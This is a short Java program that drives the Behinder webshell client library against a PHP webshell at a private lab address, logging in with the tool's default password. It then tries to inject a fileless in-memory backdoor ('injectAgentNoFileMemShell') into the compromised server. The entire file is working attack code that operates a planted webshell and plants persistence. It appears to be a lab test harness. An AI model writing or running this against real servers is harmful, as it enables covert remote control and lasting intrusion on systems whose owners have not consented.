import net.rebeyond.behinder.core.ShellService;
import org.json.JSONObject;

public class T4 {
    public static void main(String[] a) throws Exception {
        JSONObject sh = new JSONObject();
        sh.put("url", "http://192.168.142.137:8085/a_round2_form_encresp.php");
        sh.put("type", "php");
        sh.put("password", "rebeyond");
        sh.put("transProtocolId", 39);
        sh.put("id", 0);
        sh.put("headers", "");
        ShellService svc = new ShellService(sh);
        System.out.println("[1] doConnect=" + svc.doConnect());
        try {
            JSONObject t = svc.getMemShellTargetClass();
            System.out.println("[2] getMemShellTargetClass status=" + t.getString("status"));
            System.out.println("    msg=" + t.getString("msg").substring(0, Math.min(200, t.getString("msg").length())));
        } catch (Exception e) {
            System.out.println("[2] getMemShellTargetClass ERR=" + e.getMessage());
        }
        try {
            JSONObject inj = svc.injectAgentNoFileMemShell("TestAgent", "Q0xBU1M=", false);
            System.out.println("[3] injectAgentNoFileMemShell status=" + inj.getString("status"));
            System.out.println("    msg=" + inj.getString("msg").substring(0, Math.min(300, inj.getString("msg").length())));
        } catch (Exception e) {
            System.out.println("[3] inject ERR=" + e.getMessage());
        }
    }
}
